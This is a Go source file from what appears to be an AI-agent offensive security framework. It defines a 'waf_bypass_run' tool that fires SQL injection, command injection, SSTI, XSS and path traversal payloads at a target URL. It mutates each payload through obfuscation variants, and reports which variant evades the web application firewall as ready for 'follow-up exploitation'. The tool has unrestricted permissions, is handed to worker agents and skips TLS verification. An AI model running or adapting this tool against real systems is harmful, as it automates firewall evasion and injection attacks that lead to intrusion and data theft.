package server

import (
	"context"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/Autumn-27/artex/bypass"
	actool "github.com/Autumn-27/norma/tool"
)

func (s *Server) wafBypassTools() []actool.CoreTool {
	return []actool.CoreTool{s.wafBypassRunTool()}
}

func (s *Server) seedWAFBypassTools() {
	workerAgents, _ := json.Marshal([]string{"worker"})
	for _, t := range s.wafBypassTools() {
		schema, _ := json.Marshal(t.InputSchema())
		if err := s.m.PG().SeedTool(t.Name(), t.Description(), schema, workerAgents); err != nil {
			fmt.Printf("[tools] seed %s 失败：%v\n", t.Name(), err)
		}
	}
}

// wafBypassRunTool 是通用绕过引擎的执行入口：给 URL/参数/原始 payload/上下文，
// 自动做「良性基线 → 明文 payload → 变形阶梯重放」，用三方差分判定是否真的穿过，
// 返回可直接拿去利用的那个变体。不再需要为每个目标现场写 sk_waf_bypass_<target>。
func (s *Server) wafBypassRunTool() actool.CoreTool {
	return actool.Build(actool.Spec{
		Name: "waf_bypass_run",
		Description: "【通用 WAF 绕过】对单个注入点做实测绕过：先发良性基线与明文 payload 作对照，" +
			"再按上下文（sqli/cmd/ssti/xss/traversal）套用确定性变形阶梯重放，用响应差分判定" +
			"（marker 回显 / 明文被拦而变体放行 / 时间显著变长）确认是否真穿过。" +
			"只把有执行证据的变体标为 passed；状态码/长度漂移仅记为 unknown，不误报。" +
			"返回 best（可直接用于后续利用的 payload）与逐条证据。",
		Schema: map[string]any{
			"type": "object",
			"properties": map[string]any{
				"url":             map[string]any{"type": "string", "description": "注入点 URL（含其他参数即可）"},
				"param":           map[string]any{"type": "string", "description": "注入参数名，默认 id"},
				"payload":         map[string]any{"type": "string", "description": "原始 payload，如 1' OR '1'='1 / ;id / ${7*7}"},
				"kind":            map[string]any{"type": "string", "enum": []any{"sqli", "cmd", "ssti", "xss", "traversal"}, "description": "上下文，默认 sqli"},
				"method":          map[string]any{"type": "string", "enum": []any{"GET", "POST"}, "description": "默认 GET"},
				"marker":          map[string]any{"type": "string", "description": "执行/回显证据字符串（如 uid=0(root)），命中即判 passed"},
				"timeout_seconds": map[string]any{"type": "number", "description": "单请求超时，默认 20"},
				"max_variants":    map[string]any{"type": "number", "description": "最多重放几个变体，默认 8"},
			},
			"required": []any{"url", "payload"},
		},
		ReadOnly:    func(json.RawMessage) bool { return false },
		Permissions: allowAll,
		Run: func(ctx context.Context, in json.RawMessage, _ *actool.ToolContext) (actool.Result, error) {
			var a struct {
				URL     string  `json:"url"`
				Param   string  `json:"param"`
				Payload string  `json:"payload"`
				Kind    string  `json:"kind"`
				Method  string  `json:"method"`
				Marker  string  `json:"marker"`
				Timeout float64 `json:"timeout_seconds"`
				MaxVars int     `json:"max_variants"`
			}
			_ = json.Unmarshal(in, &a)
			if strings.TrimSpace(a.URL) == "" || a.Payload == "" {
				return actool.Errorf("url 和 payload 必填"), nil
			}
			if a.Param == "" {
				a.Param = "id"
			}
			if a.Timeout <= 0 || a.Timeout > 120 {
				a.Timeout = 20
			}
			if a.MaxVars <= 0 || a.MaxVars > 20 {
				a.MaxVars = 8
			}
			kind := bypass.Kind(strings.ToLower(strings.TrimSpace(a.Kind)))
			switch kind {
			case bypass.SQLi, bypass.Cmd, bypass.SSTI, bypass.XSS, bypass.Traversal:
			default:
				kind = bypass.SQLi
			}
			u, err := normalizeTargetURL(a.URL)
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			client := wafProbeClient(time.Duration(a.Timeout) * time.Second)

			base := wafReplay(ctx, client, u, a.Param, "1", strings.ToUpper(a.Method), time.Duration(a.Timeout)*time.Second)
			bad := wafReplay(ctx, client, u, a.Param, a.Payload, strings.ToUpper(a.Method), time.Duration(a.Timeout)*time.Second)

			var passed []map[string]any
			var attempts []map[string]any
			best := map[string]any{}
			for i, v := range bypass.Variants(a.Payload, kind) {
				if i >= a.MaxVars {
					break
				}
				r := wafReplay(ctx, client, u, a.Param, v.Payload, strings.ToUpper(a.Method), time.Duration(a.Timeout)*time.Second)
				verdict, reason, score := bypass.Judge(base, bad, r, a.Marker)
				attempts = append(attempts, map[string]any{
					"variant": v.Name, "payload": v.Payload, "status": r.Status,
					"length": r.Length, "verdict": verdict, "score": score, "reason": reason,
				})
				if verdict == bypass.Passed {
					passed = append(passed, map[string]any{
						"variant": v.Name, "payload": v.Payload, "status": r.Status,
						"score": score, "reason": reason,
					})
					if score > asInt(best["score"]) {
						best = passed[len(passed)-1]
					}
				}
			}

			waf := detectWAFFromResponse(fmt.Sprintf("HTTP %d", bad.Status), bad.Body)

			verdict := "skip"
			switch {
			case len(passed) > 0:
				verdict = "bypassable"
			case bypass.BlockPage(bad):
				verdict = "hard"
			}
			return actool.Text(wafJSON(map[string]any{
				"target":       a.URL,
				"kind":         kind,
				"waf_detected": waf,
				"raw_blocked":  bypass.BlockPage(bad),
				"verdict":      verdict,
				"passed":       passed,
				"best":         best,
				"attempts":     attempts,
				"note":         "best.payload 可直接用于后续利用；passed 为空说明当前阶梯没穿过，别硬编造绕过结论。",
			})), nil
		},
	})
}

// wafReplay 在指定参数上重放一次请求，返回状态/长度/耗时。
func wafReplay(ctx context.Context, client *http.Client, u *url.URL, param, payload, method string, timeout time.Duration) bypass.Response {
	start := time.Now()
	var req *http.Request
	if method == http.MethodPost {
		form := url.Values{}
		form.Set(param, payload)
		req, _ = http.NewRequestWithContext(ctx, http.MethodPost, u.String(), strings.NewReader(form.Encode()))
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	} else {
		q := *u
		vals := q.Query()
		vals.Set(param, payload) // 覆盖同名参数，避免服务端只取第一个值
		q.RawQuery = vals.Encode()
		req, _ = http.NewRequestWithContext(ctx, http.MethodGet, q.String(), nil)
	}
	if req == nil {
		return bypass.Response{Err: "构造请求失败"}
	}
	cctx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()
	resp, err := client.Do(req.WithContext(cctx))
	if err != nil {
		return bypass.Response{Err: err.Error(), Elapsed: time.Since(start)}
	}
	defer func() { _ = resp.Body.Close() }()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 256<<10))
	return bypass.Response{Status: resp.StatusCode, Body: string(body), Length: len(body), Elapsed: time.Since(start)}
}

func wafProbeClient(timeout time.Duration) *http.Client {
	return &http.Client{
		Timeout: timeout,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true}, //nolint:gosec // 授权目标实测
			DialContext:     (&net.Dialer{Timeout: timeout}).DialContext,
		},
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}
}

func asInt(v any) int {
	switch x := v.(type) {
	case int:
		return x
	case float64:
		return int(x)
	}
	return 0
}

func wafJSON(v any) string {
	b, _ := json.Marshal(v)
	return string(b)
}
